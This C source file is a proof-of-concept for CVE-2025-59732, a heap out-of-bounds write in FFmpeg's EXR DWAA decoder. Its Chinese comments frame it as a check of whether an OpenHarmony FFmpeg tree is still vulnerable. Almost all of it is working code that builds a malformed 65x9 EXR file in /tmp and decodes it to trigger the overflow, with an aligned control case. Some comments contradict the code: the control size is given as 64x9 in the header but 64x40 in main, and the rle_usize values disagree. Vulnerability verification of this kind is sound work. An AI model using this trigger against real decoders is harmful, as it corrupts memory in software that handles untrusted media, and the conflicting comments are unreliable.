/*
 * CVE-2025-59732 运行验证 PoC — third_party/ffmpeg exr.c dwa_uncompress
 * 主色重建循环固定 8x8 写越界（CWE-787 堆越界写）
 *
 * 缺陷：dwa_uncompress 的主色重建循环以
 *   for (int y = 0; y < td->ysize; y += 8)
 *     for (int x = 0; x < td->xsize; x += 8)
 *       ... for (yy<8) for (xx<8) bo[xx]...
 * 写输出，8x8 块按固定步长覆盖到下一个 8 倍数；而 td->uncompressed_data
 * 按 xsize/ysize 精确尺寸分配（channel_line_size*ysize + 64 padding）。
 * 当 xsize 不为 8 的倍数（如 65），最后一个块的 xx 越过行末；
 * 最后一行的块行 bo += 越过缓冲末尾 → 堆越界写。
 *
 * 上游修复：FFmpeg 97932677dbc2（n7.1.2 回移，2025-08-06；主线
 * f45da79b2c33）——循环里补
 *   int bw = FFMIN(8, td->xsize - x);
 *   int bh = FFMIN(8, td->ysize - y);
 *   for (yy < bh) for (xx < bw)
 * 等价性：OH third_party_ffmpeg（基线 n7.1.1）exr.c 同源；修复特征
 * （bw = FFMIN / bh = FFMIN / yy < bh / xx < bw）在树内 0 命中
 * （2026-12-17 实测）。
 *
 * 触发构造：图像 65x9（xsize=65, DWAA 块高 ysize=min(32,9)=9），
 * 4 通道 HALF；3 色 + alpha 全走 dwa。
 *   - uncompressed_size = channel_line_size*ysize = (65*8)*9 = 4680；
 *     分配 4680+64 padding（fast_malloc 还会加 +min/16+32）；
 *   - 主色循环写 yy 0..7（8 行，越过 ysize=9 之后的行）且 x=64 的块
 *     写 xx 0..7 → 列 64..71 越过 65 列 → 越过缓冲末尾 → ASan。
 *
 * 判读：
 *   trigger（65x9）：ASan heap-buffer-overflow WRITE（dwa_uncompress
 *     主色循环，convert/to_linear 写 bo[xx]）；
 *   control（64x9，8 对齐）：循环写不越界，解码正常完成；
 *   补丁版（回移 97932677）：bw=FFMIN(8,65-64)=1，只写 xx<1，
 *     不越界。
 *
 * 用法：./poc_exr_59732 trigger|control
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#include <libavcodec/avcodec.h>
#include <libavutil/frame.h>
#include <libavutil/mem.h>

/* zlib 压缩最小流：zlib header(2B) + deflate final empty fixed block(1B) + adler32(4B) */
static const uint8_t Z_EMPTY[] = {
    0x78, 0x9c, 0x03, 0x00, 0x00, 0x00, 0x00, 0x01
};

static void put32(FILE *f, int32_t v) { fwrite(&v, 4, 1, f); }
static void put64(FILE *f, int64_t v) { fwrite(&v, 8, 1, f); }
static void putattr_str(FILE *f, const char *name, const char *type, const char *val)
{
    fputs(name, f); fputc(0, f);
    fputs(type, f); fputc(0, f);
    int32_t n = (int32_t)strlen(val) + 1;
    put32(f, n);
    fwrite(val, 1, n, f);
}

/* channels 属性：chlist，每通道 = name\0 + pixelType(4) + pLinear(4)+reserved(4? 按 16B 定长)
 * OpenEXR chlist 布局：name\0, int pixelType, int pLinear(1B 实际)+ 保留 3B, int xSampling, int ySampling → 除名字外 16 字节
 */
static void put_channel(FILE *f, const char *name, int32_t ptype)
{
    fputs(name, f); fputc(0, f);
    put32(f, ptype);          /* pixel type: 0=UINT 1=HALF 2=FLOAT */
    put32(f, 0);              /* pLinear + reserved */
    put32(f, 1);              /* xSampling */
    put32(f, 1);              /* ySampling */
}

/* 上面直接手搓太容易错。改用一个干净的全缓冲构造器： */
static uint8_t *g_buf;
static size_t g_len, g_cap;
static void bput(const void *p, size_t n)
{
    if (g_len + n > g_cap) {
        g_cap = (g_len + n) * 2 + 1024;
        g_buf = realloc(g_buf, g_cap);
        if (!g_buf) { perror("realloc"); exit(5); }
    }
    memcpy(g_buf + g_len, p, n);
    g_len += n;
}
static void b32(int32_t v) { bput(&v, 4); }
static void b64v(int64_t v) { bput(&v, 8); }
static void bstr(const char *s) { bput(s, strlen(s) + 1); }
static void bbyte(uint8_t c) { bput(&c, 1); }

#include <zlib.h>

static void build_file(const char *path, int w, int h, int64_t rle_raw_size)
{
    g_len = 0;

    b32(20000630);            /* magic */
    bbyte(2); bbyte(0); bbyte(0); bbyte(0); /* version 2, flags 0 */

    /* channels chlist */
    bstr("channels"); bstr("chlist");
    size_t sizeAt = g_len; b32(0);          /* 占位 */
    size_t chBegin = g_len;
    const char *names[4] = { "B", "G", "R", "A" };
    for (int i = 0; i < 4; i++) {
        bstr(names[i]);
        b32(1);  /* pixel type HALF */
        b32(0);  /* pLinear+reserved */
        b32(1);  /* xSampling */
        b32(1);  /* ySampling */
    }
    bbyte(0);
    int32_t chSize = (int32_t)(g_len - chBegin);
    memcpy(g_buf + sizeAt, &chSize, 4);

    /* compression = DWAA（enum ExrCompr 第 9 项，0 起 → 值 8） */
    bstr("compression"); bstr("compression"); b32(1); bbyte(8);

    /* dataWindow / displayWindow */
    bstr("dataWindow"); bstr("box2i"); b32(16);
    b32(0); b32(0); b32(w - 1); b32(h - 1);
    bstr("displayWindow"); bstr("box2i"); b32(16);
    b32(0); b32(0); b32(w - 1); b32(h - 1);

    /* lineOrder */
    bstr("lineOrder"); bstr("lineOrder"); b32(1); bbyte(0);
    /* pixelAspectRatio */
    bstr("pixelAspectRatio"); bstr("float"); b32(4); b32(0x3f800000);

    bbyte(0);                  /* header end */

    /* 块 0 offset */
    size_t offAt = g_len;
    b64v(0);                   /* 占位 */

    size_t chunkAt = g_len;
    b32(0);                    /* y = 0 */
    size_t dsAt = g_len;
    b32(0);                    /* data_size 占位 */

    size_t dwaAt = g_len;
    b64v(2);                   /* version */
    b64v(0);                   /* lo_usize */
    b64v(0);                   /* lo_size */
    b64v(0);                   /* ac_size */
    size_t dcSizeAt = g_len;
    b64v(0);                   /* dc_size 占位 */
    b64v(1);                   /* rle_csize = 1 */
    b64v(2);                   /* rle_usize 占位（回填实际值） */
    b64v(rle_raw_size);        /* rle_raw_size */
    b64v(0);                   /* ac_count */
    b64v((int64_t)((w >> 3) * (((h < 32 ? h : 32) >> 3) * 3))); /* dc_count = dc_w*dc_h*3 */
    b64v(0);                   /* ac_compression */

    bbyte(2); bbyte(0);        /* skip = 2 */

    /* dc 段（在 rle 段之前被消费）：zlib 压 192B 零 */
    {
        int64_t dcn = (w >> 3) * (int64_t)(((h < 32 ? h : 32) >> 3)) * 3;
        uint8_t plain[512];
        memset(plain, 0, sizeof(plain));
        uint8_t comp[1024];
        uLongf clen = sizeof(comp);
        if (compress2(comp, &clen, plain, (uLong)(dcn * 2), 6) != Z_OK) exit(4);
        bput(comp, clen);
        int64_t dcs = (int64_t)clen;
        memcpy(g_buf + dcSizeAt, &dcs, 8);
    }
    /* rle 段：1 字节。zlib 空流首字节 0x78 —— uncompress(dest_len=1) 会
     * 解出 0 字节并 Z_OK? 空流输出 0 字节，dest_len(1) != rle_usize(1)?
     * 实际要求 dest_len == rle_usize。用 1 字节 deflate 流输出 1 字节：
     * 手搓 stored block：zlib hdr + final stored, len=1, nlen, data, adler。
     * 简单起见压 1 个 0 字节。 */
    size_t rleCsizeFieldAt = dwaAt + 5 * 8;   /* rle_csize 字段位置（第 6 个 int64） */
    {
        /* rle() 要求写满 uncompressed_size=rle_raw_size：
         * repeat 码（count>=0）写 count+1 次、耗 2 字节；
         * literal 码（count<0）拷 -count 字节、耗 1+(-count) 字节。
         * trigger raw=8：源 2 字节 {0x07,0x00} → repeat 8 字节 0，恰好写满。
         * control raw=4096：4096 = 32×128 → 32 对 (0x7F,0x00)，源 64 字节。 */
        uint8_t plain[4096];
        size_t n = 0;
        int64_t rem = rle_raw_size;
        while (rem >= 128) { plain[n++] = 0x7F; plain[n++] = 0x00; rem -= 128; }
        if (rem > 0) { plain[n++] = (uint8_t)(rem - 1); plain[n++] = 0x00; }
        if (n == 0) { plain[n++] = 0x07; plain[n++] = 0x00; } /* raw=8 兜底 */
        uint8_t comp[128];
        uLongf clen = sizeof(comp);
        if (compress2(comp, &clen, plain, n, 6) != Z_OK) exit(4);
        bput(comp, clen);
        /* rle_usize = 解压后字节数 n（也要回填：n=2 或 66） */
        int64_t rus = (int64_t)n;
        memcpy(g_buf + dwaAt + 6 * 8, &rus, 8);
        int64_t rcs = (int64_t)clen;
        memcpy(g_buf + rleCsizeFieldAt, &rcs, 8);
    }
    /* rle_usize=1 已写。rle() 期望 td->rle_data（rle_usize 字节）解压
     * dest_len==1 ✓；rle(dst=rle_raw_data, src=rle_data, comp=1,
     * uncomp=1)：raw_size 参数是 rle_raw_size —— rle() 内部 dsize=1，
     * 只写 1 字节，安全。 */

    /* 回填 data_size */
    int32_t dsz = (int32_t)(g_len - chunkAt - 8);
    memcpy(g_buf + dsAt, &dsz, 4);
    /* 回填 offset table */
    int64_t off = (int64_t)chunkAt;
    memcpy(g_buf + offAt, &off, 8);

    FILE *f = fopen(path, "wb");
    if (!f) { perror("fopen"); exit(3); }
    fwrite(g_buf, 1, g_len, f);
    fclose(f);
}

int main(int argc, char **argv)
{
    av_log_set_level(AV_LOG_TRACE);

    if (argc != 2 || (strcmp(argv[1], "trigger") && strcmp(argv[1], "control"))) {
        fprintf(stderr, "usage: %s trigger|control\n", argv[0]);
        return 2;
    }
    int control = !strcmp(argv[1], "control");

    /* trigger：65x9（xsize=65、ysize=9 双非 8 对齐 → 末块行列均越界写）；
     * control：64x40（xsize=64、块高 ysize=min(32,40)=32 双 8 对齐，
     * 同一解码路径写不越界）。rle_raw_size 用合法值 2*xsize*ysize。 */
    int w = control ? 64 : 65;
    int h = control ? 40 : 9;
    const char *path = control ? "/tmp/exr59732_control.exr" : "/tmp/exr59732_trigger.exr";
    int blk_h = h < 32 ? h : 32;
    build_file(path, w, h, 2 * w * blk_h);
    printf("case=exr59732_%s file=%s written (%zu bytes)\n", argv[1], path, g_len);

    const AVCodec *codec = avcodec_find_decoder(AV_CODEC_ID_EXR);
    if (!codec) { fprintf(stderr, "exr decoder not built\n"); return 4; }
    AVCodecContext *ctx = avcodec_alloc_context3(codec);
    if (!ctx) return 5;
    if (avcodec_open2(ctx, codec, NULL) < 0) return 6;

    /* 读文件进 packet */
    FILE *f = fopen(path, "rb");
    if (!f) return 7;
    fseek(f, 0, SEEK_END);
    long sz = ftell(f);
    fseek(f, 0, SEEK_SET);
    uint8_t *data = av_malloc(sz + AV_INPUT_BUFFER_PADDING_SIZE);
    memset(data + sz, 0, AV_INPUT_BUFFER_PADDING_SIZE);
    if (fread(data, 1, sz, f) != (size_t)sz) return 8;
    fclose(f);

    AVPacket *pkt = av_packet_alloc();
    pkt->data = data;
    pkt->size = (int)sz;
    int ret = avcodec_send_packet(ctx, pkt);
    printf("case=exr59732_%s send_packet=%d\n", argv[1], ret);

    AVFrame *frame = av_frame_alloc();
    while (avcodec_receive_frame(ctx, frame) >= 0) {
        printf("case=exr59732_%s decoded frame %dx%d fmt=%d\n",
               argv[1], frame->width, frame->height, frame->format);
        av_frame_unref(frame);
    }
    av_frame_free(&frame);
    av_packet_free(&pkt);
    avcodec_free_context(&ctx);
    av_free(data);
    printf("case=exr59732_%s done\n", argv[1]);
    return 0;
}
